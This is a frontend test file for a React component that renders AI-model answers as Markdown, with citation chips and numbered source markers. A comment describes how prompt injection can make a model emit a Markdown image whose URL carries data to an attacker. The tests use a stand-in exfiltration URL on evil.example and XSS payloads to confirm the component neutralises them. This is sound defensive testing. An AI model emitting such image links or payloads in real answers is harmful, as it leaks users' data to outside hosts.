import { describe, it, expect } from 'vitest'
import { render } from '@testing-library/react'

import { AnswerMarkdown } from '../AnswerMarkdown'

const DOC_A = 'aaaaaaaa-1111-2222-3333-444444444444'
const DOC_B = 'bbbbbbbb-1111-2222-3333-444444444444'

describe('AnswerMarkdown', () => {
  it('renders Markdown instead of raw syntax (the `**1 workspace**` bug)', () => {
    const { container } = render(<AnswerMarkdown text={'There is **1 workspace** available.'} />)
    expect(container.querySelector('strong')?.textContent).toBe('1 workspace')
    expect(container.textContent).not.toContain('**')
  })

  it('renders GFM lists', () => {
    const { container } = render(<AnswerMarkdown text={'- alpha\n- beta'} />)
    const items = Array.from(container.querySelectorAll('li')).map((li) => li.textContent)
    expect(items).toEqual(['alpha', 'beta'])
  })

  it('swaps known citation tokens for the chip', () => {
    const { container } = render(
      <AnswerMarkdown
        text={`Rent is due monthly [${DOC_A}:page_3].`}
        isCitation={(id) => id === DOC_A}
        renderCitation={(token) => <span data-testid="chip">{token}</span>}
      />,
    )
    expect(container.querySelector('[data-testid="chip"]')?.textContent).toBe(`${DOC_A}:page_3`)
    expect(container.textContent).not.toContain(`[${DOC_A}`)
  })

  it('keeps unknown citation tokens as raw text (no broken links)', () => {
    const { container } = render(
      <AnswerMarkdown
        text={`See [${DOC_B}:page_1] for details.`}
        isCitation={() => false}
        renderCitation={() => <span data-testid="chip" />}
      />,
    )
    expect(container.querySelector('[data-testid="chip"]')).toBeNull()
    expect(container.textContent).toContain(`[${DOC_B}:page_1]`)
    expect(container.querySelector('a')).toBeNull()
  })

  it('collapses adjacent duplicate chips and tightens punctuation', () => {
    const { container } = render(
      <AnswerMarkdown
        text={`Stated twice [${DOC_A}:page_2] [${DOC_A}:page_2] .`}
        isCitation={() => true}
        renderCitation={() => <span data-testid="chip">†</span>}
      />,
    )
    expect(container.querySelectorAll('[data-testid="chip"]')).toHaveLength(1)
    // The stray space the model leaves between the chip and the period
    // is tightened: "† ." → "†.".
    expect(container.textContent).toContain('†.')
    expect(container.textContent).not.toContain('† .')
  })

  it('renders citations inside Markdown structures like bold text', () => {
    const { container } = render(
      <AnswerMarkdown
        text={`**Key term** is defined in [${DOC_A}].`}
        isCitation={() => true}
        renderCitation={() => <span data-testid="chip" />}
      />,
    )
    expect(container.querySelector('strong')?.textContent).toBe('Key term')
    expect(container.querySelectorAll('[data-testid="chip"]')).toHaveLength(1)
  })

  it('keeps external links but forces new-tab + noopener', () => {
    const { container } = render(<AnswerMarkdown text={'[docs](https://example.com)'} />)
    const a = container.querySelector('a')
    expect(a?.getAttribute('href')).toBe('https://example.com')
    expect(a?.getAttribute('target')).toBe('_blank')
    expect(a?.getAttribute('rel')).toContain('noopener')
  })

  // A model answer is untrusted output: a prompt can make it emit
  // `![](https://attacker/?d=<summary of what you can see>)`, and an <img>
  // would fetch that URL from the reader's browser the moment it renders.
  // Images therefore render as text (the alt) plus a plain link that only a
  // deliberate click follows.
  describe('Markdown images', () => {
    const EXFIL = 'https://evil.example/a?d=secret'

    it('renders no <img> and makes no request for a Markdown image', () => {
      const { container } = render(<AnswerMarkdown text={`Summary done. ![x](${EXFIL})`} />)
      expect(container.querySelector('img')).toBeNull()
      expect(container.innerHTML).not.toMatch(/<img/i)
      expect(container.querySelector('[src]')).toBeNull()
    })

    it('shows the alt text and a plain, nofollow new-tab link to the URL instead', () => {
      const { container } = render(<AnswerMarkdown text={`![quarterly chart](${EXFIL})`} />)
      expect(container.textContent).toContain('quarterly chart')
      const a = container.querySelector('a') as HTMLAnchorElement
      expect(a).not.toBeNull()
      expect(a.getAttribute('href')).toBe(EXFIL)
      expect(a.getAttribute('target')).toBe('_blank')
      expect(a.getAttribute('rel')?.split(' ').sort()).toEqual(['nofollow', 'noopener', 'noreferrer'])
    })

    it('renders an image with an unsafe or empty URL as its alt text only', () => {
      const { container } = render(<AnswerMarkdown text={'![js](javascript:alert(1)) and ![none]()'} />)
      expect(container.querySelector('img')).toBeNull()
      expect(container.querySelector('a')).toBeNull()
      expect(container.textContent).toContain('js')
      expect(container.textContent).toContain('none')
    })

    it('does not fetch an image used as a link label either', () => {
      const { container } = render(<AnswerMarkdown text={`[![badge](${EXFIL})](https://example.com)`} />)
      expect(container.querySelector('img')).toBeNull()
      expect(container.textContent).toContain('badge')
    })
  })

  it('does not render raw HTML from the model', () => {
    const { container } = render(<AnswerMarkdown text={'<img src=x onerror=alert(1)>hi'} />)
    expect(container.querySelector('img')).toBeNull()
    expect(container.textContent).toContain('hi')
  })

  // QA #2: the Ask answer cites its sources as [n]; each one becomes whatever renderMarker returns.
  describe('numbered markers', () => {
    const marker = (n: number) => <button type="button" data-testid={`m${n}`}>[{n}]</button>

    it('swaps each [n], [1][3] and [2, 4] for the marker element', () => {
      const { getByTestId, container } = render(
        <AnswerMarkdown text={'Renews yearly [1]. Ends in May [1][3]; see [2, 4].'} renderMarker={marker} />,
      )
      for (const n of [2, 3, 4]) expect(getByTestId(`m${n}`)).toHaveTextContent(`[${n}]`)
      expect(container.querySelectorAll('[data-testid="m1"]')).toHaveLength(2)
      expect(container.textContent).toBe('Renews yearly [1]. Ends in May [1][3]; see [2][4].')
    })

    it('keeps [n] as text when renderMarker returns null (a number with no source)', () => {
      const { container } = render(
        <AnswerMarkdown text={'Only [9] here.'} renderMarker={(n) => (n === 9 ? null : marker(n))} />,
      )
      expect(container.querySelector('button')).toBeNull()
      expect(container.textContent).toBe('Only [9] here.')
    })

    it('leaves a Markdown link label, bracketed words and long numbers alone', () => {
      const { container } = render(
        <AnswerMarkdown text={'See [5](https://x.example), [note] and [2024].'} renderMarker={marker} />,
      )
      expect(container.querySelector('button')).toBeNull()
      expect(container.querySelector('a')?.getAttribute('href')).toBe('https://x.example')
      expect(container.textContent).toBe('See 5, [note] and [2024].')
    })

    // Review M1: markers are read from the parsed text, so code stays code, and a bracket glued to
    // a word follows the service's rule (rag.py `_glued_marker_ok`).
    it('leaves brackets in inline code and code blocks as code', () => {
      const { container } = render(
        <AnswerMarkdown text={'Read `arr[1]` first [2].\n\n```\nitems[3]\n```'} renderMarker={marker} />,
      )
      expect([...container.querySelectorAll('code')].map((c) => c.textContent?.trim())).toEqual(['arr[1]', 'items[3]'])
      expect(container.textContent).not.toContain('cite-n')
      expect(container.querySelectorAll('button')).toHaveLength(1)
      expect(container.querySelector('[data-testid="m2"]')).not.toBeNull()
    })

    it('makes a marker glued to a word a source button, but not an index or a file name', () => {
      const { container } = render(
        <AnswerMarkdown
          text={'A claim[1] holds. Open scan[2].pdf, my_list[3], obj.items[2] and arr[1]=5.'}
          renderMarker={marker}
        />,
      )
      expect([...container.querySelectorAll('button')].map((b) => b.getAttribute('data-testid'))).toEqual(['m1'])
      expect(container.textContent).toBe('A claim[1] holds. Open scan[2].pdf, my_list[3], obj.items[2] and arr[1]=5.')
    })

    it('does not put a marker button inside a link', () => {
      const { container } = render(<AnswerMarkdown text={'See [the clause [1]](https://x.example) and [2].'} renderMarker={marker} />)
      const link = container.querySelector('a')
      expect(link?.querySelector('button')).toBeNull()
      expect(container.querySelector('[data-testid="m2"]')).not.toBeNull()
    })

    it('renders [n] as plain text without renderMarker (the other answer views are unchanged)', () => {
      const { container } = render(<AnswerMarkdown text={'Cited [1].'} />)
      expect(container.querySelector('a, button')).toBeNull()
      expect(container.textContent).toBe('Cited [1].')
    })
  })
})
